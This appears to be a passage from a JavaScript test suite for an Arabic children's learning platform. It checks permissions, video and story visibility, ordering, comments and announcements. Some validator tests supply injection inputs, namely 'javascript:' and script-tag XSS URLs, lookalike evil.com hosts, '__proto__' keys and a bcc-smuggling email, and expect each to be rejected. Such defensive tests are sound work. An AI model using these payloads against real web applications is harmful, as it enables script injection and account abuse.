  ['learnAdmin', 'learnInbox', 'learnCheck', 'learnSaveVideo', 'learnDeleteVideo', 'learnSaveSection', 'learnDeleteSection', 'learnSort', 'learnOrder', 'learnReply', 'learnDeleteComment'].forEach(a => [kid, adm, par].forEach(u => assert.match(t.call(a, { url: YT, title: 'x' }, u).error, /صلاحية/, a)));
  const sec = (p) => t.call('learnSaveSection', p, sa).data.section_id;
  const first = sec({ title: 'البداية' }), lec = sec({ title: 'المحاضرات' });
  const ALL = ['student', 'parent', 'teacher', 'admin'], save = (p) => t.call('learnSaveVideo', { audience: ALL, title: 'x', url: YT, ...p }, sa);
  // اللينكات
  ['https://evil.com/watch?v=dQw4w9WgXcQ', 'javascript:alert(1)', 'https://drive.google.com.evil.com/file/d/1AbCdEfGhIjKlMnOp', '', 'dQw4w9WgXcQ'].forEach(u => assert.match(save({ url: u }).error, /يوتيوب أو جوجل درايف/, u));
  assert.match(save({ url: 'https://drive.google.com/drive/folders/1AbCdEfGhIjKlMnOp' }).error, /فولدر/);
  [[], ['superadmin'], undefined].forEach(audience => assert.match(save({ audience }).error, /يظهر لمين/));
  const v1 = save({ title: 'للكل', section_ids: [first, lec] }).data.video_id;
  const v2 = save({ title: 'أدمن بس', url: DR, audience: ['admin', 'hacker'], section_ids: [lec] }).data.video_id;
  const v3 = save({ title: 'معلمات بس', audience: ['teacher'], section_ids: [lec] }).data.video_id;
  const v4 = save({ title: 'أطفال وأولياء أمور', audience: ['student', 'parent'], section_ids: [first] }).data.video_id;
  const tch = t.login({ name: 'معلمة ثانية', pin: '222222' });
  const of = (u) => t.call('learn', {}, u).data, see = (u) => of(u).videos.map(v => v.video_id).sort();
  assert.deepStrictEqual(see(kid), [v1, v4].sort()); assert.deepStrictEqual(see(par), [v1, v4].sort());
  assert.deepStrictEqual(see(tch), [v1, v3].sort(), 'plain teacher does not see admin videos');
  assert.deepStrictEqual(see(adm), [v1, v2].sort(), 'admin is its own type');
  assert.deepStrictEqual(see(sa), [v1, v2, v3, v4].sort());
  // القسم ما فيهوش غير اللي يخص المستخدم، ولو مفيش ما يظهرش
  assert.deepStrictEqual(of(kid).sections.map(s => s.videos), [[v1, v4], [v1]]);
  save({ video_id: v1, title: 'للكل', audience: ['admin'], section_ids: [first, lec] });
  assert.deepStrictEqual(of(tch).sections.map(s => s.title), ['المحاضرات']);
  save({ video_id: v1, title: 'الدخول', section_ids: [first, lec] });
  const d = of(adm).videos.find(v => v.video_id === v2); assert.strictEqual(d.kind, 'drive'); assert.strictEqual(d.ref, '1AbCdEfGhIjKlMnOp'); assert.strictEqual(d.rkey, '0-abc');
  // فيديو موجود يتضاف لقسم جديد بترتيب محدد، وتعديله ما يغيّرش ترتيبه
  const fresh = sec({ title: 'جديد', videos: [v4, v1, v1, 'nope'] });
  save({ video_id: v4, title: 'تعديل', audience: ['student'], section_ids: [fresh] });
  assert.deepStrictEqual(of(kid).sections.find(s => s.section_id === fresh).videos, [v4, v1]);
  t.call('learnSort', { ids: [fresh, lec, first] }, sa);
  assert.deepStrictEqual(of(kid).sections.map(s => s.title), ['جديد', 'المحاضرات', 'البداية']);
  // ترتيب خاص بنوع حساب: عند الأطفال بس، والباقي على الأساسي
  const vids = (u) => of(u).sections.find(s => s.section_id === fresh).videos, order = (...orders) => t.call('learnOrder', { orders }, sa);
  save({ video_id: v4, title: 'تعديل', audience: ['student', 'parent'], section_ids: [fresh] });
  assert.ok(order({ role: 'student', section_id: fresh, ids: [v1, v4, 'nope', v1] }).ok);
  assert.deepStrictEqual(vids(kid), [v1, v4]); assert.deepStrictEqual(vids(par), [v4, v1]);
  // فيديو جديد ييجي في الآخر، والأساسي يتغير من غير ما يلمس الخاص
  const v5 = save({ title: 'جديد', section_ids: [fresh] }).data.video_id;
  assert.deepStrictEqual(vids(kid), [v1, v4, v5]);
  assert.ok(order({ role: '', section_id: fresh, ids: [v5] }).ok);
  assert.deepStrictEqual(vids(par), [v5, v4, v1], 'omitted videos are kept'); assert.deepStrictEqual(vids(kid), [v1, v4, v5]);
  assert.deepStrictEqual(t.call('learnAdmin', {}, sa).data.sections.find(s => s.section_id === fresh).orders, { student: [v1, v4] });
  assert.ok(order({ role: 'student', section_id: fresh, ids: null }).ok); assert.deepStrictEqual(vids(kid), [v5, v4, v1], 'back to the base order');
  assert.match(order({ role: 'hacker', section_id: fresh, ids: [v1] }).error, /غير معروف/); assert.match(order({ role: '', section_id: 'x', ids: [] }).error, /القسم/);
  t.call('learnDeleteVideo', { video_id: v5 }, sa);
  // ترتيب الأقسام نفسها: خاص بنوع حساب، والأساسي للباقي، وقسم جديد في الآخر
  const names = (u) => of(u).sections.map(s => s.title);
  assert.ok(order({ role: 'student', section_id: '*', ids: [first, fresh, lec, 'nope'] }).ok);
  assert.deepStrictEqual(names(kid), ['البداية', 'جديد', 'المحاضرات']); assert.deepStrictEqual(names(par), ['جديد', 'المحاضرات', 'البداية']);
  assert.ok(order({ role: '', section_id: '*', ids: [lec] }, { role: 'student', section_id: '*', ids: null }).ok);
  assert.deepStrictEqual(names(par), ['المحاضرات', 'جديد', 'البداية']); assert.deepStrictEqual(names(kid), names(par));
  order({ role: '', section_id: '*', ids: [fresh, lec, first] });
  // التعليقات: خاصة
  assert.match(t.call('learnComment', { video_id: v2, body: 'x' }, tch).error, /غير موجود/, 'not for her account type');
  assert.ok(t.call('learnComment', { video_id: v1, body: 'مش فاهم الخطوة دي' }, kid).ok);
  assert.deepStrictEqual(t.call('learnThread', { video_id: v1 }, k2).data, []);
  assert.deepStrictEqual(t.call('learnThread', { video_id: v1, user_id: 'S1' }, k2).data, [], 'user_id ignored for non developers');
  assert.deepStrictEqual(t.call('learnThread', { video_id: v1, user_id: 'S1' }, adm).data, []);
  assert.match(t.call('learnThread', { video_id: v2 }, par).error, /غير موجود/);
  assert.strictEqual(t.call('learnAdmin', {}, sa).data.unread, 1);
  const box = t.call('learnInbox', {}, sa).data; assert.strictEqual(box.length, 1); assert.strictEqual(box[0].name, 'يوسف'); assert.strictEqual(box[0].unread, 1);
  assert.strictEqual(t.call('learnThread', { video_id: v1, user_id: 'S1' }, sa).data.length, 1);
  assert.strictEqual(t.call('learnAdmin', {}, sa).data.unread, 0, 'opening marks seen');
  assert.match(t.call('learnReply', { video_id: v1, user_id: 'S2b', body: 'x' }, sa).error, /التعليق غير موجود/);
  assert.ok(t.call('learnReply', { video_id: v1, user_id: 'S1', body: 'اضغط على الزرار' }, sa).ok);
  assert.strictEqual(of(kid).videos.find(v => v.video_id === v1).unread, 1);
  assert.match(t.call('inbox', {}, kid).data.messages[0].body, /رد على تعليقك على فيديو «الدخول»[^]*اضغط على الزرار/);
  // «عرض كـ» ما يعلّمش الرد مقروء وما يكتبش
  const imp = t.call('viewAs', { user_id: 'S1' }, sa).data.token;
  assert.strictEqual(t.call('learnThread', { video_id: v1 }, imp).data.length, 2); assert.strictEqual(of(kid).videos.find(v => v.video_id === v1).unread, 1);
  assert.match(t.call('learnComment', { video_id: v1, body: 'x' }, imp).error, /المعاينة/);
  const th = t.call('learnThread', { video_id: v1 }, kid).data; assert.deepStrictEqual(th.map(c => c.mine), [true, false]);
  assert.strictEqual(of(kid).videos.find(v => v.video_id === v1).unread, 0);
  // الإخفاء والمسح
  save({ video_id: v1, title: 'الدخول', section_ids: [first, lec, fresh], visible: false });
  assert.ok(!of(kid).videos.some(v => v.video_id === v1)); assert.match(t.call('learnThread', { video_id: v1 }, kid).error, /غير موجود/);
  assert.ok(t.call('learnDeleteSection', { section_id: first }, sa).ok); assert.strictEqual(t.call('learnAdmin', {}, sa).data.videos.length, 4, 'videos stay in the library');
  assert.ok(t.call('learnDeleteVideo', { video_id: v1 }, sa).ok);
  assert.strictEqual(t.g.rows_('LearnComments').length, 0); assert.ok(!t.g.rows_('LearnSections').some(s => String(s.videos).includes(v1)));
});

test('ترتيب أقسام المنصة: المطوّر بس يغيّره، وكل نوع حساب ياخد ترتيبه', () => {
  const t = setup();
  const sa = t.login({ name: 'م.احمد', pin: '987654' }), adm = t.login({ name: 'المعلمة', pin: '482615' }), tch = t.login({ name: 'معلمة ثانية', pin: '222222' }), kid = t.login({ user_id: 'S1', pin: '1111' });
  [kid, tch, adm].forEach(u => ['homeOrderAdmin', 'homeOrderSave'].forEach(a => assert.match(t.call(a, { orders: [] }, u).error, /صلاحية/)));
  assert.deepStrictEqual(t.call('homeOrder', {}, kid).data, {});
  const save = (...orders) => t.call('homeOrderSave', { orders }, sa);
  assert.ok(save({ role: 'student', group: 'home', ids: ['/kid/games/', '/kid/learn/', '/kid/games/', 'javascript:x', 'https://evil.com'] }, { role: 'admin', group: 'kids', ids: ['/teacher/chats/'] }).ok);
  assert.deepStrictEqual(t.call('homeOrder', {}, kid).data, { home: ['/kid/games/', '/kid/learn/'] });
  assert.deepStrictEqual(t.call('homeOrder', {}, adm).data, { kids: ['/teacher/chats/'] }); assert.deepStrictEqual(t.call('homeOrder', {}, tch).data, {});
  assert.match(save({ role: 'superadmin', group: 'home', ids: [] }).error, /غير معروف/); assert.match(save({ role: 'student', group: '__proto__', ids: [] }).error, /غير معروف/);
  save({ role: 'student', group: 'home', ids: null });
  assert.deepStrictEqual(t.call('homeOrderAdmin', {}, sa).data, { admin: { kids: ['/teacher/chats/'] } });
});

test('من نحن: المطوّر بس يعدّل، والمخفي ما يخرجش للزوار، واللينكات والرقم بيتراجعوا', () => {
  const t = setup();
  const sa = t.login({ name: 'م.احمد', pin: '987654' }), adm = t.login({ name: 'المعلمة', pin: '482615' }), kid = t.login({ user_id: 'S1', pin: '1111' });
  [kid, adm, undefined].forEach(u => ['aboutAdmin', 'aboutSave'].forEach(a => assert.ok(!t.call(a, {}, u).ok)));
  assert.strictEqual(t.call('aboutInfo', {}).data, null, 'unset');
  const ph = (o) => ({ iso: 'SA', code: '966', num: '0500000001', on: false, wa: true, call: true, ...o });
  const li = (o) => ({ type: 'linkedin', value: 'www.linkedin.com/in/demo/', label: '', on: true, ...o });
  const save = (ahmad, abdullah = {}, show = false) => t.call('aboutSave', { abdullah: show, people: { ahmad, abdullah } }, sa);
  const r = save({ links: [{ type: 'email', value: 'a@example.com', on: true }, li(), li({ type: 'github', value: 'https://github.com/secret', on: false })], phone: ph() }, { links: [li({ value: 'https://example.com/abd' })], phone: ph({ num: '0500000002', on: true }) });
  assert.ok(r.ok, JSON.stringify(r)); assert.strictEqual(r.data.people.ahmad.phone.num, '500000001', 'leading zero dropped');
  let pub = t.call('aboutInfo', {});
  assert.deepStrictEqual(pub.data, { ahmad: { links: [{ type: 'email', value: 'a@example.com', label: '' }, { type: 'linkedin', value: 'https://www.linkedin.com/in/demo/', label: '' }], phone: null }, abdullah: null });
  assert.ok(!/50000000|secret|example\.com\/abd/.test(JSON.stringify(pub)), 'hidden never leaves');
  assert.strictEqual(t.call('aboutAdmin', {}, sa).data.people.ahmad.phone.num, '500000001', 'dev still sees hidden');
  assert.ok(save({ phone: ph({ num: '٠٥٠٠٠٠٠٠٠١', on: true, call: false }) }, { phone: ph({ num: '500000002', on: true }) }, true).ok);
  pub = t.call('aboutInfo', {}).data;
  assert.deepStrictEqual(pub.ahmad.phone, { code: '966', num: '500000001', wa: true, call: false }); assert.strictEqual(pub.abdullah.phone.num, '500000002');
  ['javascript:alert(1)', 'http://x.com', 'data:text/html,x', 'https://x.com/"><script>', 'https://nodot', ''].forEach(v => assert.ok(!save({ links: [li({ value: v })] }).ok, v));
  assert.ok(!save({ links: [{ type: 'email', value: 'a@b.com?bcc=x@y.com', on: true }] }).ok); assert.ok(!save({ links: [li({ type: '__proto__' })] }).ok);
  [{ num: '12' }, { code: '' }, { num: 'abc12345' }, { num: '', on: true }, { on: true, wa: false, call: false }].forEach(o => assert.ok(!save({ phone: ph(o) }).ok, JSON.stringify(o)));
  assert.strictEqual(t.call('aboutInfo', {}).data.abdullah.phone.num, '500000002', 'failed saves change nothing');
});

test('جرس الكادر: تلاوة وحديث الطفل يوصلوا لمعلمة فصله والأدمن والمطوّر باسمه، وفصلها مميز، والتسميع ياخد نجوم', () => {
  const t = setup();
  const { admin, s3 } = twoClasses(t);
  const teacher = t.login({ name: 'معلمة ثانية', pin: '222222' }), kid = t.login({ user_id: 'S1', pin: '1111' }), kid3 = t.login({ user_id: s3, pin: '3333' }), dev = t.login({ name: 'م.احمد', pin: '987654' });
  assert.ok(t.call('addTeacher', { name: 'معلمة ب', pin: '774411', class_id: t.g.rows_('Users').find(u => u.user_id === s3).class_id }, admin).ok);
  const tb = t.login({ name: 'معلمة ب', pin: '774411' });
  const ok = { surah: 112, mime: 'audio/webm', data: webm(4000), duration: 20 };
  assert.ok(t.call('submitRecitation', ok, kid).ok);
  const tn = t.call('staffNotices', {}, teacher).data;
  assert.strictEqual(tn.unread, 1); assert.strictEqual(tn.items[0].name, 'يوسف'); assert.match(tn.items[0].text, /رفع تلاوة سورة الإخلاص/); assert.strictEqual(tn.items[0].own, true);
  assert.strictEqual(t.call('staffNotices', {}, tb).data.unread, 0, 'other class teacher');
  assert.strictEqual(t.call('staffNotices', {}, dev).data.unread, 1);
  assert.ok(t.call('submitRecitation', ok, kid3).ok);
  const an = t.call('staffNotices', {}, admin).data;
  assert.strictEqual(an.unread, 2, 'admin gets all classes');
  assert.deepStrictEqual(an.items.map(x => x.own), [false, true], 'own class marked');
  assert.match(t.call('staffNotices', {}, kid).error, /صلاحية/);
  // التحديث الخفيف
  const v = t.call('staffNotices', {}, teacher).data.ver;
  assert.ok(t.call('staffNotices', { since: v }, teacher).data.same);
  assert.ok(t.call('staffNoticeRead', { sn_id: tn.items[0].sn_id }, teacher).ok);
  assert.strictEqual(t.call('staffNotices', { since: v }, teacher).data.unread, 0);
  assert.strictEqual(t.call('staffNoticeRead', { all: true }, admin).data.read, 2);
  // الحديث: لازم يكون مفتوح لفصله
  const h = { ...ok, kind: 'hadith', ref: 'h1', title: 'الكلمة الطيبة صدقة' };
  assert.strictEqual(t.call('submitRecitation', h, kid).error, 'الحديث غير متاح');
  assert.ok(t.call('saveRelease', { kind: 'hadith', item_id: 'h1', classes: [t.g.rows_('Users').find(u => u.user_id === 'S1').class_id] }, admin).ok);
  assert.strictEqual(t.call('submitRecitation', h, kid3).error, 'الحديث غير متاح', 'not released to his class');
  const hr = t.call('submitRecitation', { ...h, title: '<b>x</b> الكلمة' }, kid);
  assert.ok(hr.ok, JSON.stringify(hr)); assert.strictEqual(hr.data.kind, 'hadith'); assert.strictEqual(hr.data.label, 'حديث «الكلمة»', 'unknown id: Arabic letters only');
  assert.match(t.call('staffNotices', {}, teacher).data.items[0].text, /سمّع حديث/);
  const before = pointsOf(t, 'S1');
  assert.strictEqual(t.call('reviewRecitation', { rec_id: hr.data.rec_id, rating: 3 }, teacher).data.stars, 2);
  assert.match(t.call('reviewRecitation', { rec_id: hr.data.rec_id, rating: 3, q_surah: 1 }, teacher).error, /للسور بس/, 'no Quran button on hadith');
  assert.match(t.call('notices', {}, kid).data.find(n => /تسميعك/.test(n.text)).url, /^\/kid\/hadith\/#h-[a-z0-9_-]+$/i);
  assert.strictEqual(pointsOf(t, 'S1') - before, 2);
  assert.match(t.call('notices', {}, kid).data[0].text, /سمعت تسميعك لحديث/);
});

test('القصص: مسلسلات وحلقات بترتيب، مين يشوف، ميعاد نزول بعدّ تنازلي، إعلان أوتوماتيك، وشفتها', () => {
  const t = setup();
  const sa = t.login({ name: 'م.احمد', pin: '987654' }), adm = t.login({ name: 'المعلمة', pin: '482615' }), kid = t.login({ user_id: 'S1', pin: '1111' }), tch = t.login({ name: 'معلمة ثانية', pin: '222222' });
  [kid, adm].forEach(u => assert.match(t.call('storySaveSeries', { title: 'x' }, u).error, /صلاحية/));
  const s1 = t.call('storySaveSeries', { title: 'حكايات قبل الهلال' }, sa).data.series_id, s2 = t.call('storySaveSeries', { title: 'ليالي قنديل' }, sa).data.series_id;
  const yt = 'https://youtu.be/dQw4w9WgXcQ';
  const ep = (o) => t.call('storySaveEpisode', Object.assign({ series_id: s1, url: yt, audience: ['student', 'parent', 'teacher', 'admin'] }, o), sa);
  assert.match(ep({ title: 'x', url: 'https://evil.com/v' }).error, /يوتيوب/);
  assert.match(ep({ title: 'x', audience: [] }).error, /لمين/);
  const e1 = ep({ title: 'الجيش اللي وقّفته طيور', ann: { on: true, audience: ['student', 'parent'] } });
  assert.ok(e1.ok, JSON.stringify(e1)); assert.strictEqual(e1.data.announced, 2);
  const kidAnn = t.call('inbox', {}, kid).data.anns; assert.ok(kidAnn.some(a => a.title === 'الحلقة نزلت: الجيش اللي وقّفته طيور' && a.cta === 'story:' + e1.data.ep_id && /youtube\.com\/watch\?v=dQw4w9WgXcQ/.test(a.link)), 'live ann carries the episode');
  const later = Date.now() + 3 * 864e5;
  const e2 = ep({ title: 'لفّ الدنيا', publish_at: later, ann: { on: true, audience: ['all'] } }).data;
  assert.strictEqual(e2.scheduled, true);
  // الغلاف ما يكشفش رقم فيديو الحلقة المقفولة
  ep({ ep_id: e2.ep_id, title: 'لفّ الدنيا', publish_at: later, cover: yt, ann: { on: true, audience: ['all'] } });
  assert.strictEqual(t.call('stories', {}, kid).data.series[0].next.cover, '');
  const ek = ep({ title: 'للأطفال بس', audience: ['student'] }).data.ep_id;
  let k = t.call('stories', {}, kid).data;
  assert.strictEqual(k.series.length, 1, 'empty series hidden');
  assert.deepStrictEqual(k.series[0].episodes.map(e => e.title), ['الجيش اللي وقّفته طيور', 'للأطفال بس']);
  assert.strictEqual(k.series[0].next.title, 'لفّ الدنيا'); assert.strictEqual(k.series[0].next.ref, undefined, 'locked: no link'); assert.strictEqual(k.series[0].next.publish_at, later);
  assert.ok(!t.call('stories', {}, tch).data.series[0].episodes.some(e => e.ep_id === ek), 'kid-only hidden from teacher');
  assert.ok(!t.call('inbox', {}, kid).data.anns.some(a => a.title === 'حلقة جديدة: لفّ الدنيا'), 'scheduled ann not yet');
  assert.match(t.call('storyWatched', { ep_id: e2.ep_id }, kid).error, /غير موجودة/);
  // تعديل الميعاد قبل النزول: الإعلان القديم يتشال ويتعمل جديد
  const before = t.g.rows_('Messages').length;
  ep({ ep_id: e2.ep_id, title: 'لفّ الدنيا', publish_at: later + 3600e3, ann: { on: true, audience: ['all'] } });
  assert.strictEqual(t.g.rows_('Messages').length, before);
  assert.strictEqual(Number(t.g.rows_('Messages').slice(-1)[0].starts_at), later + 3600e3);
  // شفتها
  assert.ok(t.call('storyWatched', { ep_id: e1.data.ep_id }, kid).ok); t.call('storyWatched', { ep_id: e1.data.ep_id }, kid);
  assert.strictEqual(t.call('stories', {}, kid).data.series[0].episodes[0].watched, true);
  const ad = t.call('storiesAdmin', {}, sa).data;
  assert.deepStrictEqual(ad.episodes.find(e => e.ep_id === e1.data.ep_id).views, { total: 1, student: 1, parent: 0, teacher: 0, admin: 0 });
  assert.strictEqual(t.call('storyViews', { ep_id: e1.data.ep_id }, sa).data[0].name, 'يوسف');
  // الترتيب والنقل
  assert.ok(t.call('storySort', { series_id: s1, episodes: [ek, e1.data.ep_id] }, sa).ok);
  assert.deepStrictEqual(t.call('stories', {}, kid).data.series[0].episodes.map(e => e.ep_id), [ek, e1.data.ep_id]);
  ep({ ep_id: ek, series_id: s2, title: 'للأطفال بس', audience: ['student'] });
  assert.ok(t.call('storySort', { series: [s2, s1] }, sa).ok);
  assert.deepStrictEqual(t.call('stories', {}, kid).data.series.map(s => s.title), ['ليالي قنديل', 'حكايات قبل الهلال']);
  assert.match(t.call('storyDeleteSeries', { series_id: s2 }, sa).error, /امسح حلقات/);
  assert.ok(t.call('storyDeleteEpisode', { ep_id: e2.ep_id }, sa).ok);
  assert.ok(!t.g.rows_('Messages').some(m => m.title === 'الحلقة نزلت: لفّ الدنيا'), 'unstarted ann removed');
  assert.match(ep({ title: 'x', ann: { on: true, audience: ['class'] } }).error, /الفصول/);
});

test('الإعلان المجدول: تذكير قبله بيوم، وزرار لحلقة معيّنة، وإعادة العرض للكل، وتسميع الحديث من جديد بيحل مكان القديم', () => {
  const t = setup();
  const sa = t.login({ name: 'م.احمد', pin: '987654' }), adm = t.login({ name: 'المعلمة', pin: '482615' }), kid = t.login({ user_id: 'S1', pin: '1111' });
  const s1 = t.call('storySaveSeries', { title: 'حكايات' }, sa).data.series_id;
  const ep = t.call('storySaveEpisode', { series_id: s1, title: 'ح١', url: 'https://youtu.be/dQw4w9WgXcQ', audience: ['student'] }, sa).data.ep_id;
  // زرار لحلقة معيّنة
  const a1 = t.call('sendMessage', { kind: 'ann', audience: 'student', title: 'تصويت', poll: ['يونس', 'يوسف'], cta: 'story:' + ep, push: false }, sa).data.msg_id;
  assert.strictEqual(t.g.rows_('Messages').find(m => m.msg_id === a1).cta, 'story:' + ep);
  t.call('sendMessage', { kind: 'ann', audience: 'student', title: 'x', body: 'y', cta: 'story:SEdeadbeef', push: false }, sa);
  assert.strictEqual(t.g.rows_('Messages').slice(-1)[0].cta, '', 'unknown episode dropped');
  // مرة واحدة لكل حساب، وإعادة العرض
  assert.ok(t.call('msgRead', { ids: [a1] }, kid).ok);
  assert.strictEqual(t.call('inbox', {}, kid).data.anns.find(a => a.msg_id === a1).read, true);
  assert.match(t.call('annReshow', { msg_id: a1 }, adm).error, /غير موجود/, 'not her announcement');
  assert.strictEqual(t.call('annReshow', { msg_id: a1 }, sa).data.reset, 1);
  assert.strictEqual(t.call('inbox', {}, kid).data.anns.find(a => a.msg_id === a1).read, false);
  // التذكير قبل الميعاد بيوم
  const at = Date.now() + 864e5 + 3600e3;
  const a2 = t.call('sendMessage', { kind: 'ann', audience: 'student', title: 'تصويت الأسبوع', poll: ['يونس', 'يوسف'], starts_at: at, push: false }, sa).data.msg_id;
  t.g.annRemind_(); assert.strictEqual(t.call('staffNotices', {}, sa).data.items.filter(n => n.kind === 'rem').length, 0, 'not yet');
  const real = Date.now; Date.now = () => real() + 2 * 3600e3;
  try { t.g.annRemind_(); t.g.annRemind_(); } finally { Date.now = real; }
  const rem = t.call('staffNotices', {}, sa).data.items.filter(n => n.kind === 'rem');
  assert.strictEqual(rem.length, 1, 'once'); assert.match(rem[0].text, /بكرا هيطلع التصويت «تصويت الأسبوع»/); assert.strictEqual(rem[0].ref, a2);
  // تسميع الحديث من جديد
  const cid = t.g.rows_('Users').find(u => u.user_id === 'S1').class_id;
  assert.ok(t.call('saveRelease', { kind: 'hadith', item_id: 'h1', classes: [cid] }, adm).ok);
  const h = { kind: 'hadith', ref: 'h1', title: 'الكلمة', mime: 'audio/webm', data: webm(4000), duration: 10 };
  const r1 = t.call('submitRecitation', h, kid).data, r2 = t.call('submitRecitation', h, kid).data;
  const mine = t.call('myRecitations', {}, kid).data.filter(r => r.kind === 'hadith');
  assert.deepStrictEqual(mine.map(r => r.rec_id), [r2.rec_id], 'replaced'); assert.notStrictEqual(r1.rec_id, r2.rec_id);
});

test('إعلان الحلقة التشويقي: بلينك مقطع وعدّاد لحد ما الحلقة تنزل، ويتعدّل مكانه، وبعدها إعلان بالحلقة نفسها', () => {
  const t = setup();
  const sa = t.login({ name: 'م.احمد', pin: '987654' }), kid = t.login({ user_id: 'S1', pin: '1111' });
  const s1 = t.call('storySaveSeries', { title: 'حكايات' }, sa).data.series_id;
  const pub = Date.now() + 2 * 864e5;
  const base = { series_id: s1, title: 'الجيش', url: 'https://youtu.be/dQw4w9WgXcQ', audience: ['student'], publish_at: pub };
  const r = t.call('storySaveEpisode', { ...base, ann: { on: true, audience: ['student'], teaser_on: true, teaser: 'https://youtu.be/aqz-KE-bpKQ' } }, sa);
  assert.ok(r.ok, JSON.stringify(r)); assert.strictEqual(r.data.announced, 2, 'teaser + scheduled live');
  let anns = t.call('inbox', {}, kid).data.anns;
  const tz = anns.find(a => a.title === 'قريبًا: الجيش');
  assert.ok(tz && tz.ref === 'cd' && tz.ends_at === pub && /aqz-KE-bpKQ/.test(tz.link) && tz.pinned, 'teaser with link + countdown');
  assert.ok(!anns.some(a => a.title === 'الحلقة نزلت: الجيش'), 'live not yet');
  // تعديل الميعاد: التشويقي نفسه يتعدّل (ما يظهرش تاني كأنه جديد)
  t.call('msgRead', { ids: [tz.msg_id] }, kid);
  const r2 = t.call('storySaveEpisode', { ...base, ep_id: r.data.ep_id, publish_at: pub + 3600e3, ann: { on: true, audience: ['student'], teaser_on: true, teaser: 'https://youtu.be/aqz-KE-bpKQ' } }, sa).data;
  assert.strictEqual(r2.announced, 1, 'only the scheduled live ann is rebuilt');
  anns = t.call('inbox', {}, kid).data.anns;
  const tz2 = anns.find(a => a.title === 'قريبًا: الجيش');
  assert.strictEqual(tz2.msg_id, tz.msg_id); assert.strictEqual(tz2.ends_at, pub + 3600e3); assert.strictEqual(tz2.read, true);
  // بعد النزول: التشويقي يختفي والإعلان بالحلقة يظهر
  const real = Date.now; Date.now = () => real() + 3 * 864e5;
  try {
    anns = t.call('inbox', {}, kid).data.anns;
    assert.ok(!anns.some(a => a.title === 'قريبًا: الجيش'), 'teaser gone');
    assert.ok(anns.some(a => a.title === 'الحلقة نزلت: الجيش' && /dQw4w9WgXcQ/.test(a.link)), 'live shows');
  } finally { Date.now = real; }
  // لو اتلغى المقطع التشويقي، الشغال يخلص
  t.call('storySaveEpisode', { ...base, ep_id: r.data.ep_id, ann: { on: true, audience: ['student'], teaser_on: false } }, sa);
  assert.ok(!t.call('inbox', {}, kid).data.anns.some(a => a.title === 'قريبًا: الجيش'));
});

for (const [name, fn] of tests) {
  try { fn(); console.log('✔', name); } catch (e) { failed++; console.log('✘', name, '\n   ', e.message); }
}
console.log(`\n${tests.length - failed}/${tests.length} passed`);
process.exit(failed ? 1 : 0);
